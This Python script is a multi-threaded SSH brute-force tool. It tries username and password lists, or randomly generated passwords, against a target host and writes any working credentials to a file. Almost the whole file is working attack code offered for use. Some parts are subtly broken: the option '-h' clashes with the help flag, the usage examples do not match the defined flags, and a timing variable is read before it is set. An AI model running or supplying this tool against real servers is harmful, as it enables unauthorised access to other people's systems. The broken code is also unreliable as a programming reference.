#!/usr/bin/env python3
"""
SSH Brute Force - Advanced Version
An advanced SSH brute-forcing script that supports username lists, password lists,
password generation, multi-threading, and retry mechanisms.

Usage:
    python advance_ssh_brute.py -h <hostname> -U <userlist> -P <passlist> [options]

Examples:
    python advance_ssh_brute.py -h 192.168.1.100 -U users.txt -P passwords.txt
    python advance_ssh_brute.py -h 192.168.1.100 -u admin -P passwords.txt -t 10
    python advance_ssh_brute.py -h 192.168.1.100 -U users.txt -g -l 8 -c lower,digit
"""

import argparse
import sys
import time
import socket
import string
import random
import threading
import queue
import paramiko
from datetime import datetime


class SSHBruteWorker(threading.Thread):
    """Worker thread for SSH brute-forcing."""
    
    def __init__(self, task_queue, result_queue, hostname, port, timeout, retries, retry_delay, stop_event):
        super().__init__()
        self.task_queue = task_queue
        self.result_queue = result_queue
        self.hostname = hostname
        self.port = port
        self.timeout = timeout
        self.retries = retries
        self.retry_delay = retry_delay
        self.stop_event = stop_event
        self.daemon = True
        
    def try_password(self, username, password):
        """Attempt to connect with given credentials."""
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        
        try:
            client.connect(
                self.hostname,
                port=self.port,
                username=username,
                password=password,
                timeout=self.timeout,
                allow_agent=False,
                look_for_keys=False
            )
            return True, None
        except paramiko.AuthenticationException:
            return False, "Authentication failed"
        except socket.timeout:
            return False, "Connection timeout"
        except socket.error as e:
            return False, f"Socket error: {e}"
        except paramiko.SSHException as e:
            return False, f"SSH error: {e}"
        except Exception as e:
            return False, f"Unexpected error: {e}"
        finally:
            try:
                client.close()
            except:
                pass
    
    def try_with_retry(self, username, password):
        """Try credentials with retry mechanism."""
        for attempt in range(self.retries):
            if self.stop_event.is_set():
                return False, "Stopped"
            
            success, error = self.try_password(username, password)
            
            if success:
                return True, None
            
            if attempt < self.retries - 1:
                time.sleep(self.retry_delay)
        
        return False, f"Failed after {self.retries} attempts"
    
    def run(self):
        """Run the worker thread."""
        while not self.stop_event.is_set():
            try:
                username, password = self.task_queue.get(timeout=1)
            except queue.Empty:
                continue
            
            success, error = self.try_with_retry(username, password)
            
            if success:
                self.result_queue.put(('success', username, password))
                self.stop_event.set()
            else:
                self.result_queue.put(('failed', username, password, error))
            
            self.task_queue.task_done()


class AdvancedSSHBruteForce:
    """Advanced SSH brute-force attack tool with multi-threading."""
    
    def __init__(self, hostname, port, usernames, passwords, threads=10, timeout=10, 
                 retries=3, retry_delay=5, generate_passwords=False, password_length=8, 
                 charset=None):
        self.hostname = hostname
        self.port = port
        self.usernames = usernames if isinstance(usernames, list) else [usernames]
        self.passwords = passwords if isinstance(passwords, list) else [passwords]
        self.threads = threads
        self.timeout = timeout
        self.retries = retries
        self.retry_delay = retry_delay
        self.generate_passwords = generate_passwords
        self.password_length = password_length
        self.charset = charset or 'lower,digit'
        self.found_credentials = None
        self.stop_event = threading.Event()
        
    def load_usernames(self):
        """Load usernames from file."""
        if isinstance(self.usernames, list):
            return self.usernames
        
        try:
            with open(self.usernames, 'r') as f:
                usernames = [line.strip() for line in f if line.strip()]
            return usernames
        except FileNotFoundError:
            print(f"[-] Error: Username file '{self.usernames}' not found.")
            sys.exit(1)
        except Exception as e:
            print(f"[-] Error reading username file: {e}")
            sys.exit(1)
    
    def load_passwords(self):
        """Load passwords from file."""
        if isinstance(self.passwords, list):
            return self.passwords
        
        if self.generate_passwords:
            return self.generate_password_list()
        
        try:
            with open(self.passwords, 'r') as f:
                passwords = [line.strip() for line in f if line.strip()]
            return passwords
        except FileNotFoundError:
            print(f"[-] Error: Password file '{self.passwords}' not found.")
            sys.exit(1)
        except Exception as e:
            print(f"[-] Error reading password file: {e}")
            sys.exit(1)
    
    def generate_password_list(self):
        """Generate passwords based on charset and length."""
        chars = ''
        if 'lower' in self.charset:
            chars += string.ascii_lowercase
        if 'upper' in self.charset:
            chars += string.ascii_uppercase
        if 'digit' in self.charset:
            chars += string.digits
        if 'special' in self.charset:
            chars += string.punctuation
        
        if not chars:
            chars = string.ascii_lowercase + string.digits
        
        # Generate a limited set of passwords
        passwords = []
        max_passwords = 10000  # Limit to prevent infinite generation
        
        for _ in range(min(1000, max_passwords)):
            password = ''.join(random.choice(chars) for _ in range(self.password_length))
            if password not in passwords:
                passwords.append(password)
        
        return passwords
    
    def save_credentials(self, username, password):
        """Save found credentials to file."""
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        with open('found_credentials.txt', 'a') as f:
            f.write(f"[{timestamp}] Host: {self.hostname}:{self.port} | User: {username} | Pass: {password}\n")
        print(f"\n[+] Credentials saved to 'found_credentials.txt'")
    
    def run(self):
        """Run the brute-force attack with multi-threading."""
        usernames = self.load_usernames()
        passwords = self.load_passwords()
        
        total_combinations = len(usernames) * len(passwords)
        
        print(f"[*] Starting advanced SSH brute-force attack on {self.hostname}:{self.port}")
        print(f"[*] Usernames: {len(usernames)} | Passwords: {len(passwords)}")
        print(f"[*] Total combinations: {total_combinations}")
        print(f"[*] Threads: {self.threads} | Timeout: {self.timeout}s | Retries: {self.retries}")
        print("-" * 60)
        
        # Create task and result queues
        task_queue = queue.Queue()
        result_queue = queue.Queue()
        
        # Fill task queue with all combinations
        for username in usernames:
            for password in passwords:
                task_queue.put((username, password))
        
        # Start worker threads
        workers = []
        for _ in range(self.threads):
            worker = SSHBruteWorker(
                task_queue, result_queue,
                self.hostname, self.port,
                self.timeout, self.retries, self.retry_delay,
                self.stop_event
            )
            worker.start()
            workers.append(worker)
        
        # Monitor results
        checked = 0
        start_time = time.time()
        
        while checked < total_combinations and not self.stop_event.is_set():
            try:
                result = result_queue.get(timeout=1)
                checked += 1
                
                result_type, *data = result
                
                if result_type == 'success':
                    username, password = data
                    elapsed = time.time() - start_time
                    print(f"\n" + "=" * 60)
                    print(f"[+] SUCCESS! Found valid credentials!")
                    print(f"[+] Host: {self.hostname}:{self.port}")
                    print(f"[+] Username: {username}")
                    print(f"[+] Password: {password}")
                    print(f"[+] Time elapsed: {elapsed:.2f}s")
                    print("=" * 60)
                    self.found_credentials = (username, password)
                    self.save_credentials(username, password)
                    self.stop_event.set()
                    break
                else:
                    username, password, error = data
                    rate = checked / elapsed if elapsed > 0 else 0
                    print(f"[-] Failed: {username}:{password} ({error}) - Rate: {rate:.2f}/s  ", end='\r')
                    
            except queue.Empty:
                if self.stop_event.is_set():
                    break
                continue
        
        # Wait for all tasks to complete
        self.stop_event.set()
        task_queue.join()
        
        elapsed = time.time() - start_time
        
        if not self.found_credentials:
            print("\n" + "-" * 60)
            print(f"[-] Attack completed. No valid credentials found.")
            print(f"[*] Total attempts: {checked}/{total_combinations}")
            print(f"[*] Time elapsed: {elapsed:.2f}s")
            print(f"[*] Average rate: {checked/elapsed:.2f} attempts/s" if elapsed > 0 else "")
        
        return self.found_credentials is not None


def main():
    """Main entry point."""
    parser = argparse.ArgumentParser(
        description='SSH Brute Force - Advanced Version',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python advance_ssh_brute.py -h 192.168.1.100 -U users.txt -P passwords.txt
  python advance_ssh_brute.py -h 192.168.1.100 -u admin -P passwords.txt -t 10
  python advance_ssh_brute.py -h 192.168.1.100 -U users.txt -g -l 8 -c lower,digit
  python advance_ssh_brute.py -h 192.168.1.100 -U users.txt -P passwords.txt --threads 20
        """
    )
    
    parser.add_argument('-h', '--host', required=True, help='Target SSH server hostname or IP')
    parser.add_argument('-P', '--port', type=int, default=22, help='SSH port (default: 22)')
    parser.add_argument('-U', '--usernames', required=True, 
                        help='Username or username list file')
    parser.add_argument('-p', '--passwords', 
                        help='Password list file (use -g for generated passwords)')
    parser.add_argument('-t', '--threads', type=int, default=10, 
                        help='Number of threads (default: 10)')
    parser.add_argument('--timeout', type=int, default=10, 
                        help='Connection timeout in seconds (default: 10)')
    parser.add_argument('-r', '--retries', type=int, default=3, 
                        help='Number of retries on failure (default: 3)')
    parser.add_argument('-d', '--delay', type=int, default=5, 
                        help='Delay between retries in seconds (default: 5)')
    
    # Password generation options
    parser.add_argument('-g', '--generate', action='store_true',
                        help='Generate passwords instead of using a file')
    parser.add_argument('-l', '--length', type=int, default=8,
                        help='Password length for generation (default: 8)')
    parser.add_argument('-c', '--charset', default='lower,digit',
                        help='Character set for password generation: lower, upper, digit, special (default: lower,digit)')
    
    args = parser.parse_args()
    
    # Validate arguments
    if not args.generate and not args.passwords:
        print("[-] Error: Either -p/--passwords or -g/--generate is required")
        sys.exit(1)
    
    # Determine if usernames/passwords are files or single values
    usernames = args.usernames
    passwords = args.passwords if not args.generate else None
    
    # Create SSH brute-forcer instance
    brute = AdvancedSSHBruteForce(
        hostname=args.host,
        port=args.port,
        usernames=usernames,
        passwords=passwords,
        threads=args.threads,
        timeout=args.timeout,
        retries=args.retries,
        retry_delay=args.delay,
        generate_passwords=args.generate,
        password_length=args.length,
        charset=args.charset
    )
    
    # Run the attack
    try:
        brute.run()
    except KeyboardInterrupt:
        print("\n[-] Attack interrupted by user.")
        sys.exit(0)


if __name__ == '__main__':
    main()
